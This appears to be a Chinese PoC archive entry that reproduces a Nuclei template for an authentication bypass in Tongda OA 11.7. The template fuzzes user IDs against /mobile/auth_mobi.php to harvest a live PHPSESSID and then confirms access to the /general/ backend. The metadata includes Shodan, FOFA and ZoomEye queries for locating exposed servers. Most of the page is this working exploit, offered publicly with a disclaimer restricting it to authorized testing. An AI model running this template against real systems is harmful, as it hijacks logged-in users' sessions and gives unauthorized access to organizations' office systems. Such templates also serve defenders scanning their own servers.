---
title: 'tongda-auth-bypass: Tongda OA 11.7 - Authentication Bypass'
cve: ''
severity: 高危
type: ''
vendor: tongda2000
product: Tongda OA 11.7
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-auth-bypass.yaml
biupoc_url: https://poc.biu.life/ti/vfMzOpthYcq_dHSKCnW82cQlkV4YuA_cwmGC2_C4QuzhBgjjqBohHraGbW_5NgBUM0_n5VDwm57Ii6AFEwkBLlg0SsvxwxB267U
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-auth-bypass.yaml
- https://s4e.io/tools/tongda-auth-bypass-detection-scanner
- https://s4e.io/tools/tongda-oa-authentication-bypass
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://github.com/myh0st/scripts/blob/master/tongda-v11-session-disclosure-login-bypass.py
---

# tongda-auth-bypass: Tongda OA 11.7 - Authentication Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vfMzOpthYcq_dHSKCnW82cQlkV4YuA_cwmGC2_C4QuzhBgjjqBohHraGbW_5NgBUM0_n5VDwm57Ii6AFEwkBLlg0SsvxwxB267U) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Tongda OA 11.7
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Tongda OA is a collaborative office automation software independently developed by Beijing Tongda Xinke Technology Co., LTD v11.7 has the interface query online user function, when the user is online, it will return PHPSESSION so that it can log in to the background system.

## PoC

```yaml
id: tongda-auth-bypass

info:
  name: Tongda OA 11.7 - Authentication Bypass
  author: HuTa0
  severity: high
  description: |
    Tongda OA is a collaborative office automation software independently developed by Beijing Tongda Xinke Technology Co., LTD v11.7 has the interface query online user function, when the user is online, it will return PHPSESSION so that it can log in to the background system.
  reference:
    - https://s1xhcl.github.io/2021/03/13/%E9%80%9A%E8%BE%BEOA-v11-7-%E5%9C%A8%E7%BA%BF%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E/
  classification:
    cpe: cpe:2.3:a:tongda2000:office_anywhere:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 200
    vendor: tongda2000
    product: office_anywhere
    shodan-query: title:"通达OA"
    fofa-query: title="通达OA"
    zoomeye-query: app="通达OA"
  tags: tongda,auth-bypass,fuzz,vuln

http:
  - raw:
      - |
        GET /mobile/auth_mobi.php?isAvatar=1&uid={{uid}}&P_VER=0 HTTP/1.1
        Host: {{Hostname}}
      - |
        GET /general/ HTTP/1.1
        Host: {{Hostname}}

    payloads:
      uid: helpers/wordlists/numbers.txt
    stop-at-first-match: true
    matchers:
      - type: dsl
        dsl:
          - "len(body_1) == 0"
          - '!contains(body_1, "RELOGIN")'
          - "contains(header_1,'PHPSESSID=')"
          - "status_code_1 == 200 && status_code_2 == 200"
          - "contains(body_2,'user_id:') && contains(body_2,'user_name:') && contains(body_2,'var loginUser')"
        condition: and
# digest: 4b0a00483046022100f2cf05fd8e27358adff2aa8197573f8dc04513592e312640e983cfa06d3f4b84022100ed0e5b5939e84b2242974e7e56106b2cbbe08ee458fe15024a690d105b4a070a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_tongda-auth-bypass-tongda-oa-11-7-authentication-bypass.yaml`](../../pocs/2025/2025_tongda-auth-bypass-tongda-oa-11-7-authentication-bypass.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-auth-bypass.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-auth-bypass.yaml
- https://s4e.io/tools/tongda-auth-bypass-detection-scanner
- https://s4e.io/tools/tongda-oa-authentication-bypass
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://github.com/myh0st/scripts/blob/master/tongda-v11-session-disclosure-login-bypass.py
